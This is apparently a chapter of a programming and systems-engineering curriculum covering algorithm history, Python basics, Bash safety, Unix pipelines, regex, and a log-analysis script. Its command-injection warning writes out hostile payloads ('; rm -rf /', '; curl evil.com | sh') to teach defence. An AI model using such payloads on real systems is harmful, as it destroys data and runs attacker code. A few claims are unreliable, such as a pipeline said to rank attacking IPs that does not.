# Stage 3: Computational Thinking and Programming
**The Architecture of Thought and the Living Script**

**Prerequisites**: [Stage 0: Digital Literacy](stage-00-digital-computer-literacy.md) · [Stage 1: Computing Foundations](stage-01-computing-foundations.md) · [Stage 2: OS & Linux Entry](stage-02-os-and-linux-entry.md)  
**Goal**: Discover how human curiosity and problem-solving translate into mechanical instructions, trace the 1,200-year genealogy of algorithms, master memory allocation and data structures from first principles, harness control flow and defensive exception handling, wield Bash and Python as complementary engineering tools, construct composable text pipelines, parse patterns with regular expressions, and interact directly with operating system processes.  
**Next Stage**: [Stage 4: Networking Foundations](stage-04-networking-foundations.md) · **Reference**: [Soulful Transformation Ledger](../curriculum/soulful-transformation-ledger.md)

---

## 1. The Idiot Savant: Why We Instruct the Machine

Imagine hiring an assistant who possesses two staggering qualities. First, they can perform five billion arithmetic calculations in a single second without breaking a sweat. Second, they have absolutely zero common sense, zero intuition, and no understanding of what anything means.

If you tell this assistant, "Go to the kitchen and grab a cup of coffee," they will immediately walk straight into the nearest wall, break their nose, and fall down because you did not tell them to turn the doorknob first. If you tell them, "Wait until the water boils," and the stove is not turned on, they will stand motionless in the kitchen until they die of dehydration.

Your computer's Central Processing Unit (CPU) is that assistant.

A modern processor is an astonishing feat of physics: billions of microscopic microscopic silicon field-effect transistors switching electrical charges on and off in fractions of a nanosecond. But at the physical level, the processor understands only one thing: whether a particular wire has a high electrical voltage (~1.0V) or a low electrical voltage (~0.0V). It has no concept of a "web page," an "operating system," a "database," or a "customer."

When a software engineer sits down at a workbench, their job is not to "write code" for the sake of typing syntax. Their job is to bridge the vast, terrifying abyss between **fuzzy, ambiguous human intent** and **ruthlessly literal, deterministic physical execution**.

We call this discipline **computational thinking**. It is not a programming language; it is the mental habit of taking a sprawling, chaotic real-world situation, breaking it into bite-sized causal pieces, identifying repeating patterns, ignoring irrelevant noise, and formulating an unambiguous recipe that even a blind collection of transistors can execute to produce the exact same truth every single time.

---

## 2. The 1,200-Year-Old Word: The Living Genealogy of the Algorithm

Before we write a single line of Python or Bash, we must ask a fundamental question: where does our vocabulary come from?

Whenever modern engineers discuss software, two words appear constantly: **algorithm** and **algebra**. Neither originated in Silicon Valley, nor at Bell Labs, nor in the defense laboratories of World War II. They were born more than twelve centuries ago in the fertile intellectual oasis of 9th-century Baghdad.

Around the year 820 CE, a Persian polymath and scholar named **Muḥammad ibn Mūsā al-Khwārizmī** worked at the famous *Bayt al-Ḥikma* (the Grand Library or House of Wisdom). Al-Khwarizmi was confronted with practical, messy human problems: how to divide inherited estates according to complex legal rules, how to calculate land surveys after annual river floods, how to measure trade profits, and how to compute planetary orbits.

To solve these, he wrote two monumental texts:

First, *Kitāb al-Jamʿ wat-Tafrīq bi-Ḥisāb al-Hind* ("The Book of Addition and Subtraction According to the Hindu Calculation"). In this manuscript, he introduced the Hindu decimal positional numeral system (including the concept of zero, *ṣifr*) to the Western world. More importantly, he laid down step-by-step mechanical procedures for calculating arithmetic operations on paper. When this text was translated into Latin in the 12th century, the opening words read: *Dixit Algorizmi* ("Thus spoke Al-Khwarizmi"). European mathematicians began referring to the step-by-step procedures themselves as *algorismus*, which across centuries of linguistic evolution became our modern word **algorithm**.

Second, he wrote *Al-Kitāb al-mukhtaṣar fī ḥisāb al-jabr wal-muqābala* ("The Compendious Book on Calculation by Completion and Balancing"). The Arabic word **_al-jabr_** literally meant "the reunion of broken parts" or "setting a fractured bone." In mathematics, it referred to moving a subtracted quantity to the other side of an equation to restore balance. That single word gave humanity **algebra**.

When you write an equation in code or design a procedure to process server logs, you are practicing the intellectual art of 9th-century Baghdad.

In the 1840s, **Ada Lovelace** recognized that Charles Babbage's mechanical Analytical Engine could manipulate symbols representing music or letters, not just numbers. She published what is recognized as the world's first computer algorithm—a step-by-step procedure to compute Bernoulli numbers. A century later, in 1936, **Alan Turing** formalized the algorithm mathematically as an abstract machine reading and writing symbols on an endless tape.

An **algorithm** is simply this: **a finite, unambiguous, deterministic sequence of steps that transforms a known input into a predictable output.**

```mermaid
flowchart TD
    A(["Incident Detected: Web Request Failing"]) --> B["Check Network Interface & Link State"]
    B --> C{"Interface Up & Carrier Detected?"}
    C -- "No" --> D["Alert: Physical Link Down"]
    C -- "Yes" --> E["Query Service Health Endpoint"]
    E --> F{"HTTP Status Code == 200?"}
    F -- "Yes" --> G["Report: Service Operational"]
    F -- "No" --> H{"Failure Count >= 3?"}
    H -- "Yes" --> I["Trigger PagerDuty Escalation"]
    H -- "No" --> J["Increment Failure Counter & Sleep 5s"]
    J --> E
```

When an engineer maps a diagnostic procedure into pseudocode, they are designing an algorithm before syntax gets in the way:

```text
FUNCTION monitor_endpoint(target_url, max_retries):
    failures = 0
    WHILE failures < max_retries:
        response = send_http_get(target_url, timeout=2.0)
        IF response.status_code == 200:
            RETURN "HEALTHY"
        ELSE:
            failures = failures + 1
            log_warning("Probe failed (" + failures + "/" + max_retries + ")")
            sleep(5)
    RETURN "UNHEALTHY"
```

---

## 3. The Anatomy of Memory: Boxes, Labels, and Voltage

What actually happens inside your computer when you write a line of code like `port = 8080`?

In physical RAM, there are no "variables." There is only an astronomical grid of microscopic capacitors and transistors arranged like numbered post office boxes along an endless avenue. Each 8-bit group (a byte) has an absolute numerical physical address, such as `0x7ffee4b28a10`.

When you write in a high-level language like Python, the interpreter acts as an estate manager:
1. It requests a chunk of memory from the operating system's heap.
2. It writes the bit pattern for the integer `8080` into those memory cells.
3. It creates an entry in its internal symbol table linking the human-friendly name `port` to that memory address.

A **variable** is not the data itself; it is a **named reference** pointing to a value stored in physical memory.

```python
hostname = "web-01"       # str: text label identifying the server
ssh_port = 22             # int: whole integer identifying the transport port
load_avg = 1.45           # float: real decimal representing 1-minute load
is_healthy = True         # bool: discrete boolean truth state
cluster_leader = None     # NoneType: explicit absence of an elected master

# Explicit type conversion across boundaries
port_as_string = str(ssh_port)       # Converts integer 22 to string "22"
configured_port = int("8080")        # Parses numeric string into integer 8080
```

### Why Data Types Exist
Why does Python or any other language force us to care about whether something is an `int`, `float`, `str`, or `bool`?

Because in physical silicon, **all of them are just strings of 1s and 0s.** 

If you inspect four raw bytes in RAM and observe the binary pattern `01000001 01000010 01000011 01000100`, what is it?
- If the CPU interprets it as an integer, it is `1,094,861,636`.
- If the CPU interprets it as ASCII text, it is `"ABCD"`.
- If the CPU executes it as machine code, it is a sequence of x86 instructions (`inc ecx`, `inc edx`, etc.).

The **data type** is the lens of interpretation. It tells the compiler or runtime interpreter which physical CPU instructions to execute: whether to send the bytes to the integer Arithmetic Logic Unit (ALU), route them to the Floating-Point Unit (FPU), or handle them as an array of characters.

Dividing two integers in Python 3 (`5 / 2`) intentionally produces a `float` (`2.5`) to prevent silent truncation. Conversely, computer floating-point arithmetic represents decimals using powers of two (IEEE 754), which means numbers like `0.1` cannot be stored with infinite precision. This explains why `0.1 + 0.2` in almost every programming language evaluates to `0.30000000000000004` rather than `0.3`.

---

## 4. The Railroad Switch and the Rotating Wheel: Control Flow

A program that executes line by line from top to bottom without variation is nothing more than a tape recording. What gives software its power to react to a volatile world is **control flow**: the ability to alter its path through memory based on changing conditions.

### The Railroad Switch: Conditional Branching
In 1854, English mathematician **George Boole** published *An Investigation of the Laws of Thought*, establishing that all human logical deductions can be reduced to two states: `True` and `False` (1 and 0).

In software, a conditional statement (`if`, `elif`, `else`) acts like a mechanical railroad switch. The train speeds down the track; when it reaches the junction, an electrical relay interrogates the state of the world. If the expression evaluates to `True`, the track switches left; otherwise, the train continues right.

```python
cpu_percent = 88.5
memory_percent = 94.2

if cpu_percent > 90.0 and memory_percent > 90.0:
    print("CRITICAL: Both CPU and memory exhausted. System collapse imminent.")
elif cpu_percent > 90.0 or memory_percent > 90.0:
    print("WARNING: Single resource bottleneck detected. Investigate process table.")
else:
    print("OK: System resource consumption within nominal operational bounds.")
```

> **The Boundary Trap**: The overwhelming majority of production crashes occur at boundary values. Is an alert triggered when `cpu_percent > 90` or `cpu_percent >= 90`? If the threshold is 90.0, a value of exactly 90.0 behaves completely differently depending on whether you included the equality operator `=`. Always test your logic against boundary edges.

### The Rotating Wheel: Iteration and Loops
Engineers automate tasks so humans do not have to perform repetitive manual drudgery. Loops give a program the power to spin a sequence of instructions repeatedly:

- **`for` loops**: Used when the boundary or collection is known in advance (traversing a list of servers, reading lines of a file, iterating across a numeric `range`).
- **`while` loops**: Used when the repetition is governed by an unpredictable external condition (waiting for a network socket to open, retrying an operation until success or timeout).

```python
# Iterating across a known sequence of hostnames
nodes = ["node-01.infra", "node-02.infra", "node-03.infra"]
for node in nodes:
    print(f"Pinging heartbeat interface on {node}...")

# Polling an unstable socket with a maximum retry guard
retries = 0
connected = False

while not connected and retries < 3:
    retries += 1
    print(f"Connection attempt {retries} of 3...")
    if retries == 2:
        connected = True
        print("TCP handshake established successfully.")
```

Two keywords alter loop behavior on the fly:
- `break`: Smashes the loop immediately, jumping control to the first statement outside it.
- `continue`: Aborts the remainder of the current iteration and jumps immediately to the next cycle.

An unconstrained `while` loop whose exit condition never becomes `False` becomes an **infinite loop**, consuming 100% of a CPU core while thrashing the process scheduler. Every `while` loop must possess a deterministic exit guarantee.

---

## 5. The Clean Room: Functions, Scope, and the Call Stack

In the early decades of computing, programmers wrote code using line numbers and jumped across files using `GOTO` statements. The result was what computer science pioneer **Edsger W. Dijkstra** famously condemned in 1968 as "spaghetti code": a chaotic, unmaintainable tangled web where changing a variable on line 20 secretly corrupted a calculation on line 4,000.

The antidote was **structured programming** and the invention of the **function**.

A function is a self-contained, named workshop. It takes declared inputs (**parameters**), performs a specific transformation in isolation, and hands back a result (**return**).

```python
def validate_port_number(port):
    """Validate whether an integer represents a legal TCP/UDP port (1..65535)."""
    if not isinstance(port, int):
        return False
    return 1 <= port <= 65535

print(validate_port_number(443))    # True: valid HTTPS port
print(validate_port_number(70000))  # False: exceeds 16-bit unsigned integer maximum
```

### The Call Stack in Physical Memory
How does the CPU keep track of where to return when a function finishes?

It uses a fundamental hardware memory region called the **call stack**. Think of it as a physical spring-loaded stack of cafeteria trays:

1. When a function is called, the CPU pushes a new **stack frame** onto the top of the stack. This frame contains the function's incoming arguments, its local variables, and the memory address of the instruction that called it.
2. The function runs inside this private room. Local variables exist *only* inside this frame.
3. When the function hits `return`, the CPU pops the frame off the stack and discards it. The local variables evaporate from memory, and the CPU resumes execution exactly where it left off.

This separation of realms is called **variable scope**. Variables created inside a function are **local**; variables created at the top level of a file are **global**. Relying on global variables inside functions destroys modularity and introduces hidden coupling that makes debugging a nightmare.

---

## 6. The Memory Cabinets: Choosing the Right Data Structure

Data does not exist as isolated integers floating in space. To model real infrastructure—server fleets, routing tables, user sessions—we must organize data into collections.

In computing, there is no single "best" data structure. Every structure represents an engineering trade-off between lookup speed, memory consumption, ordering, and mutability:

- **List (`list`)**: A dynamic, ordered sequence of items enclosed in square brackets `[ ]`. Ideal when order matters (e.g., timestamps in an event log). Items can be appended, modified, or removed.
- **Tuple (`tuple`)**: An immutable, ordered record enclosed in parentheses `( )`. Once created, its contents cannot be altered. Perfect for fixed records that must not be accidentally changed (e.g., an `(ip_address, port)` pair).
- **Dictionary (`dict`)**: An associative key-value map enclosed in curly braces `{ }`. Under the hood, Python uses an optimized **hash table** that allows the CPU to locate any value by its key in near-instantaneous, constant time ($O(1)$), whether the dictionary holds five keys or five million.
- **Set (`set`)**: An unordered collection of unique elements enclosed in `{ }`. Adding a duplicate item has no effect. Used for deduplication and rapid mathematical set operations (intersections, unions, differences).

```python
# Dictionaries: O(1) key-value associative lookups
service_registry = {
    "ssh": 22,
    "dns": 53,
    "http": 80,
    "https": 443,
}

# The .get() method safely retrieves a value or returns a default fallback
ldap_port = service_registry.get("ldap", 389)

# Sets: Collapsing duplicates down to unique identity
raw_connections = ["10.0.0.5", "10.0.0.8", "10.0.0.5", "10.0.0.12", "10.0.0.8"]
unique_remote_hosts = set(raw_connections)  # {"10.0.0.5", "10.0.0.8", "10.0.0.12"}
```

---

## 7. When the World Breaks: Defensive Programming and Exceptions

Beginner programmers assume the world is friendly: that configuration files always exist, networks never drop packets, and users never type `"potato"` into a port number field.

Systems engineers know that the world is chaotic, hostile, and actively falling apart.

When an operation cannot complete—such as trying to open a non-existent file or dividing by zero—the language runtime cannot guess what you want. Instead, it raises an **exception**, creating an error object and unwinding the call stack until it finds code prepared to handle it. If no handler exists, the program crashes with a raw traceback.

**Defensive programming** means anticipating failures and handling them gracefully using `try`, `except`, and `finally`:

```python
user_input_port = "not_a_valid_port"

try:
    port_number = int(user_input_port)
    print(f"Binding listener to port {port_number}...")
except ValueError as err:
    print(f"Configuration parse error: {err}")
    port_number = 8080
    print(f"Falling back to default port {port_number}.")
finally:
    print(f"Initialization sequence complete. Active port: {port_number}.")
```

### The Cardinal Rules of Error Handling
1. **Never use a bare `except:` clause**: Catching all exceptions blindly catches `KeyboardInterrupt` (preventing you from stopping the program with Ctrl+C) and masks syntax typos. Always catch specific exceptions: `except (FileNotFoundError, PermissionError):`.
2. **Fail loudly with context**: If a backup script fails, do not print `"Error"`. Print what failed, which file was being processed, which remote host refused the connection, and what error code the kernel returned.

---

## 8. The Two Screwdrivers: Python and Bash in Systems Engineering

New engineers often ask: "Should I learn Bash or Python?"

The question misunderstands the tools. They are not competitors; they are two entirely different screwdrivers designed for two completely different screws:

- **Bash** is the native interactive glue of the Unix operating system. It excels at launching system binaries, piping text streams between independent processes, and orchestrating short system automation scripts.
- **Python** is a general-purpose, high-level language with rich data structures, an extensive standard library, and robust object-oriented and functional abstractions. It excels at parsing complex configurations, talking to REST APIs, handling floating-point metrics, and building resilient tooling.

### The Sacred Bash Invariants
When writing production shell scripts, the shell's loose default error handling can cause catastrophic accidents. Consider a script containing:
`rm -rf /var/log/$APP_NAME/`

If `$APP_NAME` is unset or empty due to a typo, Bash silently evaluates the command as `rm -rf /var/log//`, wiping out all system logs!

To protect your systems, every production Bash script begins with the defensive safety oath: `set -euo pipefail`.

```bash
#!/usr/bin/env bash
set -euo pipefail

TARGET_DIR="/var/log/audit"

if [[ -d "$TARGET_DIR" ]]; then
    echo "Directory exists: $TARGET_DIR"
else
    echo "ERROR: Directory $TARGET_DIR does not exist." >&2
    exit 1
fi
```

Let us dissect what `set -euo pipefail` enforces token by token:
- `-e`: (Exit immediately) If any pipeline or command returns a non-zero exit status, terminate the script instantly.
- `-u`: (Unset variables) If the script attempts to expand an uninitialized variable, treat it as an error and exit immediately instead of substituting an empty string.
- `-o pipefail`: By default, a pipeline returns the exit code of its *last* command, masking failures that occurred earlier in the pipe. With `pipefail`, if any stage in `cmd1 | cmd2 | cmd3` fails, the pipeline returns that error code.

Always surround variable references with double quotes (`"$TARGET_DIR"`). An unquoted variable containing spaces (`"my logs"`) will be split into two separate arguments by the shell's word-splitting parser, causing bizarre and destructive bugs.

---

## 9. The Universal River: Standard Streams, Pipelines, and Unix Text Tools

In 1964, **Douglas McIlroy** of Bell Labs articulated a vision that transformed computing forever:
> "Write programs that do one thing and do it well. Write programs to work together. Write programs to handle text streams, because that is a universal interface."

This is the **Unix Philosophy**. Instead of building one colossal, bloated monolith that attempts to do everything, Unix provides small, razor-sharp tools that can be dynamically linked together like Lego blocks.

Every process launched by the kernel is born with three standard communication channels (file descriptors):
- `0` (`stdin`): Standard Input (incoming data stream from keyboard or pipe)
- `1` (`stdout`): Standard Output (normal operational output stream)
- `2` (`stderr`): Standard Error (unbuffered diagnostics, error messages, and alerts)

### Dissecting an Incident Investigation Pipeline
Imagine an authentication crisis on a production bastion host. Thousands of failed login attempts are flooding the server. How do we extract the top 5 attacking IP addresses?

```bash
grep -nE 'error|failed' /var/log/syslog | awk '{print $1, $2, $3, $5, $NF}' | head -n 5
```

Let us trace this pipeline across the operating system:
1. `grep -nE 'error|failed' /var/log/syslog`: The `grep` binary opens `/var/log/syslog`, scans each line using its regular-expression engine for lines matching `error` or `failed`, prefixes matching lines with their line numbers (`-n`), and emits them to its `stdout`.
2. The pipe character `|`: The Linux kernel allocates an internal circular memory buffer (a unidirectional pipe) and connects the `stdout` of `grep` directly to the `stdin` of `awk`.
3. `awk '{print $1, $2, $3, $5, $NF}'`: The `awk` pattern-scanning processor parses each incoming line into whitespace-delimited fields, extracts fields 1 through 3 (date and time), field 5 (the daemon name), and `$NF` (the very last field on the line), writing the filtered columns to its own `stdout`.
4. `head -n 5`: Captures the stream and displays the first 5 lines before closing its input pipe, which signals the upstream processes to terminate cleanly via a `SIGPIPE` signal.

---

## 10. The Grammar of Shapes: Regular Expressions

In 1951, American mathematician **Stephen Cole Kleene** described the mathematical foundations of what he termed *regular sets* and finite automata. In 1968, **Ken Thompson** incorporated this mathematical formalization into the `ed` text editor for the PDP-7 operating system.

When Thompson wanted a standalone utility to search files globally for a regular expression and print matching lines, he created a tool whose name directly mirrored the `ed` editor command:
$$g / re / p \implies \text{Global} \; / \; \text{Regular Expression} \; / \; \text{Print} \implies \mathbf{grep}$$

A **regular expression** (regex) is a domain-specific language for describing patterns and shapes of text:

```bash
grep -E '([0-9]{1,3}\.){3}[0-9]{1,3}' /var/log/auth.log | head -n 5
```

Let us decode the pattern `([0-9]{1,3}\.){3}[0-9]{1,3}` token by token:
- `[0-9]`: A character class matching any single ASCII digit from 0 through 9.
- `{1,3}`: A quantifier specifying between 1 and 3 repetitions of the preceding token.
- `\.`: An escaped literal dot (since an unescaped `.` in regex matches any character whatsoever).
- `(...)`: A capturing group enclosing the octet and its trailing dot.
- `{3}`: Exactly 3 repetitions of the grouped octet and dot (e.g., `192.168.1.`).
- `[0-9]{1,3}`: The final fourth octet without a trailing dot.

In Python, the `re` module gives us programmatic access to this engine:

```python
import re

auth_log_line = "May 14 03:22:01 edge-01 sshd[28412]: Failed password for invalid user admin from 198.51.100.42 port 54322 ssh2"

match = re.search(r"from (([0-9]{1,3}\.){3}[0-9]{1,3}) port ([0-9]+)", auth_log_line)
if match:
    attacker_ip = match.group(1)
    source_port = match.group(3)
    print(f"Detected unauthorized SSH attempt from {attacker_ip} on port {source_port}")
```

Notice the prefix `r` before the pattern string: `r"..."` denotes a **raw string** in Python, preventing Python from interpreting backslashes before passing the string to the regex engine.

---

## 11. Talking to the Kernel: Files, Descriptors, and Child Processes

Software does not live in an isolated vacuum. To perform useful work, code must reach out into the physical world: reading configuration files from solid-state storage, querying hardware network metrics, and launching helper executables.

### The System Call and the File Descriptor
When your Python script opens a file on disk, it cannot touch the NVMe controller directly (remember Ring 3 vs Ring 0 from Stage 2). It issues a `sys_open` system call to the Linux kernel.

If the file exists and permissions allow access, the kernel allocates an entry in the system-wide open file table and hands back a small, positive integer called a **file descriptor** (`fd`). Every read and write operation references this integer.

When you finish reading, you must close the descriptor. If a program opens thousands of files in a loop without closing them, the operating system exhausts its per-process file descriptor limit (`RLIMIT_NOFILE`), and every subsequent attempt to open a file or establish a network socket crashes with `OSError: [Errno 24] Too many open files`.

Python solves this elegantly with the **context manager** protocol: the `with` statement.

```python
from pathlib import Path
import subprocess

# 1. Reading file streams safely with the context manager protocol
log_file = Path("/var/log/syslog")
if log_file.exists():
    with log_file.open("r", encoding="utf-8", errors="replace") as stream:
        for line_number, raw_line in enumerate(stream, start=1):
            if "CRITICAL" in raw_line:
                print(f"Line {line_number}: {raw_line.strip()}")

# 2. Spawning child processes deterministically without shell interpretation
probe_result = subprocess.run(
    ["uname", "-a"],
    capture_output=True,
    text=True,
    check=False,
)
print("Kernel identification:", probe_result.stdout.strip())
```

Notice how `subprocess.run()` passes arguments as a list of strings (`["uname", "-a"]`) rather than passing a single string with `shell=True`. 

> **Security Alert: Command Injection**: When you pass `shell=True`, Python invokes `/bin/sh` to parse and interpret your command string. If any portion of that string includes unvalidated input from an untrusted user, an attacker can append `; rm -rf /` or `; curl evil.com | sh`, achieving immediate arbitrary code execution inside your infrastructure. Passing arguments as an explicit array bypasses shell parsing entirely, invoking the binary directly via the `execve` system call.

---

## 12. Hands-On Workbench: Building the Incident Log Analyzer

Now we take our tools to the engineering workbench. We will build a production-grade incident analysis utility: `log_summary.py`.

This tool must:
1. Accept the path to a server authentication log file via command-line arguments.
2. Validate that the target file exists, failing loudly and cleanly if absent.
3. Stream the file line by line (ensuring minimal memory consumption even if the log file is 50 gigabytes in size).
4. Use a regular expression to extract the source IP address of failed authentication attempts.
5. Aggregate attempt frequencies using a hash map (`dict`).
6. Sort and display the top 5 attacking IP addresses with clean tabular formatting.
7. Return standard Unix exit codes: `0` for success, `1` for missing files, and `2` for incorrect command usage.

```python
#!/usr/bin/env python3
"""log_summary.py - Analyze authentication logs for malicious IP frequency."""

import re
import sys
from pathlib import Path

def parse_failed_logins(log_path):
    """Read a log file and return a mapping of IP addresses to failed attempt counts."""
    path = Path(log_path)
    if not path.is_file():
        raise FileNotFoundError(f"Target log file does not exist: {log_path}")

    ip_counter = {}
    ip_pattern = re.compile(r"from (([0-9]{1,3}\.){3}[0-9]{1,3})")

    with path.open("r", encoding="utf-8", errors="replace") as stream:
        for line in stream:
            if "Failed password" in line or "authentication failure" in line:
                match = ip_pattern.search(line)
                if match:
                    ip = match.group(1)
                    ip_counter[ip] = ip_counter.get(ip, 0) + 1

    return ip_counter

def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <path_to_auth_log>", file=sys.stderr)
        sys.exit(2)

    target_file = sys.argv[1]
    try:
        counts = parse_failed_logins(target_file)
    except FileNotFoundError as err:
        print(f"FATAL: {err}", file=sys.stderr)
        sys.exit(1)

    print(f"--- Top Malicious IP Addresses in {target_file} ---")
    sorted_threats = sorted(counts.items(), key=lambda item: item[1], reverse=True)
    for rank, (ip, count) in enumerate(sorted_threats[:5], start=1):
        print(f"#{rank} {ip:<18} -> {count} attempts")

if __name__ == "__main__":
    main()
```

### The Workbench Challenge
Before proceeding to [Stage 4: Networking Foundations](stage-04-networking-foundations.md), verify your mental model on these real-world scenarios:
1. **The Ghost Variable**: If a junior engineer writes `count = 0` inside a function and then expects `count` to be `1` in the main script after calling the function, what architectural component of memory is responsible for disappointing them?
2. **The Runaway Log**: A Python script reads a log with `lines = f.readlines()`. It works perfectly in staging on a 2-megabyte sample log, but crashes with an out-of-memory `MemoryError` when deployed to production against a 30-gigabyte log file. Why does `for line in f:` survive while `f.readlines()` crashes?
3. **The Silent Failure**: A Bash script runs `cat access.log | grep "500" | wc -l`. If `access.log` does not exist, why does the pipeline exit with status `0` unless `set -o pipefail` is active?
